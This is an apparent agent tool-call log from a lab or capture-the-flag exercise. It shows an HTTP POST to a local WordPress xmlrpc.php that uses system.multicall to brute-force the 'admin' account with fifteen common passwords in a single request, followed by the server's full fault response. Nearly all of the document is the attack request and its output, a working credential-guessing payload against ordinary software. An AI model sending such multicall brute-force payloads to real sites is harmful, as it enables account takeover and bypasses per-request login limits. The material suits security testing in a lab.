# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: xmlrpc_multicall_bruteforce_ad
- **Call ID**: 3IgE1PEPavWizuyMXkQOO9NaZoC

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: <?xml version="1.0" encoding="UTF-8"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>admin</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>password</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>123456</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>rce</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>RCE</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>flag</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>ctf</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>wordpress</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>admin123</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>rce123</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>root</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>test</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>demo</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>chile</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>wp-admin</string></value></data></array></value></member></struct></value></data></array></value></param></params></methodCall>
content-type: text/xml
https: auto
keyword: faultCode
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32800/xmlrpc.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32800/xmlrpc.php)
[info] request packet (4536 bytes):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32800
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 4309

<?xml version="1.0" encoding="UTF-8"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>admin</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>password</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>123456</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>rce</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>RCE</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>flag</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>ctf</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>wordpress</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>admin123</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>rce123</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>root</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>test</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>demo</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>chile</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogged</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>wp-admin</string></value></data></array></value></member></struct></value></data></array></value></param></params></methodCall>
[info] remote 127.0.0.1:32800 is open
[info] dns: 169ns, connect: 189.424µs, server: 53.773248ms, total: 54.946127ms
[info] response: HTTP/1.1 200 OK (body size: 3952)
[info] request packet [size:4536] saved to /home/djx/yakit-projects/temp/http-request-689839702.txt
[info] response packet [size:4169] saved to /home/djx/yakit-projects/temp/http-response-902968342.txt
[info] response packet (4169 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 11:59:56 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 3952

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <params>
    <param>
      <value>
      <array><data>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
  <value><struct>
  <member><name>faultCode</name><value><int>-32601</int></value></member>
  <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
</struct></value>
</data></array>
      </value>
    </param>
  </params>
</methodResponse>

[info] searching keyword pattern: faultCode
[info] keyword match:
  14 |       <value>
  15 |       <array><data>
  16 |   <value><struct>
  17 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  18 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  19 | </struct></value>
  20 |   <value><struct>

[info] keyword match:
  18 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  19 | </struct></value>
  20 |   <value><struct>
  21 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  22 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  23 | </struct></value>
  24 |   <value><struct>

[info] keyword match:
  22 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  23 | </struct></value>
  24 |   <value><struct>
  25 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  26 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  27 | </struct></value>
  28 |   <value><struct>

[info] keyword match:
  26 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  27 | </struct></value>
  28 |   <value><struct>
  29 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  30 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  31 | </struct></value>
  32 |   <value><struct>

[info] keyword match:
  30 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  31 | </struct></value>
  32 |   <value><struct>
  33 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  34 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  35 | </struct></value>
  36 |   <value><struct>

[info] keyword match:
  34 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  35 | </struct></value>
  36 |   <value><struct>
  37 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  38 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  39 | </struct></value>
  40 |   <value><struct>

[info] keyword match:
  38 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  39 | </struct></value>
  40 |   <value><struct>
  41 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  42 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  43 | </struct></value>
  44 |   <value><struct>

[info] keyword match:
  42 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  43 | </struct></value>
  44 |   <value><struct>
  45 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  46 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  47 | </struct></value>
  48 |   <value><struct>

[info] keyword match:
  46 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  47 | </struct></value>
  48 |   <value><struct>
  49 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  50 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  51 | </struct></value>
  52 |   <value><struct>

[info] keyword match:
  50 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  51 | </struct></value>
  52 |   <value><struct>
  53 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  54 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  55 | </struct></value>
  56 |   <value><struct>

[info] keyword match:
  54 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  55 | </struct></value>
  56 |   <value><struct>
  57 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  58 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  59 | </struct></value>
  60 |   <value><struct>

[info] keyword match:
  58 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  59 | </struct></value>
  60 |   <value><struct>
  61 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  62 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  63 | </struct></value>
  64 |   <value><struct>

[info] keyword match:
  62 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  63 | </struct></value>
  64 |   <value><struct>
  65 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  66 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  67 | </struct></value>
  68 |   <value><struct>

[info] keyword match:
  66 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  67 | </struct></value>
  68 |   <value><struct>
  69 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  70 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  71 | </struct></value>
  72 |   <value><struct>

[info] keyword match:
  70 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  71 | </struct></value>
  72 |   <value><struct>
  73 >   <member><name>faultCode</name><value><int>-32601</int></value></member>
                        ^~~~~~~~~~                                              
  74 |   <member><name>faultString</name><value><string>server error. requested method wp.getUsersBlogged does not exist.</string></value></member>
  75 | </struct></value>
  76 | </data></array>

``````````

## STDERR

(empty)
